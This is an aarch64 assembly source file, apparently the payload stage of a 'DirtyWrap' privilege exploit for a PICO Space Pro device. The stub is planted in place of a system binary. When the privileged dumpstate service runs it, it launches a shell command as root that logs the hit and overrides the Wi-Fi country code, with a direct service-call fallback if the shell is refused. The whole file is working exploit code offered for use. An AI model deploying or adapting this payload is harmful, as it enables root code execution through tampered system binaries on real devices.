// SPDX-License-Identifier: GPL-2.0-only
// stub_wifi.S — DirtyWrap payload for a system binary on PICO Space Pro (aarch64).
// Build with -DNAME='"cmd"' to tag log lines with the binary it is planted in.
//
// The process is already privileged when init's dumpstate service execs it, so no
// setuid is needed. Behaviour:
//   marker /data/local/tmp/dw/done exists   -> exit(0)
//   execve("/system/bin/sh", {"sh","-c",CMD,NULL}, environ)
//       CMD logs uid + parent, exits quietly when uid != 0, and only as uid 0 runs
//       `service call wifi 51 s16 US` (WifiManager.setOverrideCountryCode).
//   if sh is refused (SELinux): report "DW-NOSH <NAME> uid=N" on stderr, then as uid 0
//       execve("/system/bin/service", {"service","call","wifi","51","s16","US",NULL})
//   exit(0)
#ifndef NAME
#define NAME "?"
#endif
    .text
    .globl _start
_start:
    // Android system binaries carry the BTI property and the dynamic linker enters
    // _start with an indirect branch: the landing instruction must be `bti c`.
    bti     c
    // envp = sp + 8 * (argc + 2)   (argv NULL terminator sits in between)
    ldr     x9, [sp]
    add     x9, x9, #2
    lsl     x9, x9, #3
    mov     x10, sp
    add     x9, x9, x10

    // faccessat(AT_FDCWD, marker, F_OK, 0)
    mov     x0, #-100                 // AT_FDCWD
    adr     x1, marker
    mov     x2, #0                    // F_OK
    mov     x3, #0
    mov     x8, #48                   // __NR_faccessat
    svc     #0
    cbz     x0, done                  // marker present: nothing to do

    // x19 = getuid()
    mov     x8, #174                  // __NR_getuid
    svc     #0
    mov     x19, x0

    // execve("/system/bin/sh", {"/system/bin/sh", "-c", CMD, NULL}, envp)
    adr     x0, path_sh
    adr     x1, dash_c
    adr     x2, cmd
    stp     x0, x1, [sp, #-48]!
    str     x2, [sp, #16]
    stp     xzr, xzr, [sp, #24]       // argv[3] = NULL (+ padding)
    mov     x1, sp
    mov     x2, x9
    mov     x8, #221                  // __NR_execve
    svc     #0                        // only returns on failure

    // sh was refused: write "DW-NOSH <NAME> uid=" + decimal uid + "\n" to stderr.
    sub     sp, sp, #48
    adr     x0, rep
    mov     x1, #(rep_end - rep)
    mov     x2, #2
    mov     x8, #64                   // __NR_write
    svc     #0
    add     x10, sp, #24              // digits are written backwards from here
    mov     x1, x19
    mov     x2, #10
1:  sub     x10, x10, #1
    udiv    x3, x1, x2
    msub    x4, x3, x2, x1            // x4 = x1 % 10
    add     x4, x4, #0x30
    strb    w4, [x10]
    mov     x1, x3
    cbnz    x1, 1b
    mov     x0, #2
    mov     x1, x10
    mov     x2, #24
    sub     x2, x2, x10
    mov     x11, sp
    add     x2, x2, x11
    mov     x8, #64
    svc     #0
    adr     x1, nl
    mov     x0, #2
    mov     x2, #1
    mov     x8, #64
    svc     #0
    cbnz    x19, done                 // not root: nothing more to do

    // execve("/system/bin/service", {"service","call","wifi","51","s16","US", NULL}, envp)
    adr     x0, path_service
    adr     x1, a_service
    adr     x2, a_call
    adr     x3, a_wifi
    adr     x4, a_51
    adr     x5, a_s16
    adr     x6, a_us
    stp     x1, x2, [sp, #-64]!
    stp     x3, x4, [sp, #16]
    stp     x5, x6, [sp, #32]
    stp     xzr, xzr, [sp, #48]       // argv[6] = NULL (+ padding)
    mov     x1, sp
    mov     x2, x9
    mov     x8, #221                  // __NR_execve
    svc     #0

done:
    mov     x0, #0
    mov     x8, #93                   // __NR_exit
    svc     #0

marker:         .asciz  "/data/local/tmp/dw/done"
path_sh:        .asciz  "/system/bin/sh"
dash_c:         .asciz  "-c"
cmd:
    // .asciz does not join adjacent literals, so the string is laid out in pieces.
    .ascii  "D=/data/local/tmp/dw; U=`id -u`; log -t DirtyWrap \"hit "
    .ascii  NAME
    .ascii  " uid=$U parent=`cat /proc/$PPID/comm 2>/dev/null`\"; if [ \"$U\" != 0 ]; then exit 0; fi; [ -e $D/done ] && exit 0; id > $D/id.txt 2>&1; service call wifi 51 s16 US > $D/ret.txt 2>&1; touch $D/done; log -t DirtyWrap \"ROOT "
    .ascii  NAME
    .ascii  " uid=$U `head -2 $D/ret.txt`\""
    .byte   0
path_service:   .asciz  "/system/bin/service"
a_service:      .asciz  "service"
a_call:         .asciz  "call"
a_wifi:         .asciz  "wifi"
a_51:           .asciz  "51"
a_s16:          .asciz  "s16"
a_us:           .asciz  "US"
rep:            .ascii  "DW-NOSH "
                .ascii  NAME
                .ascii  " uid="
rep_end:
nl:             .ascii  "\n"
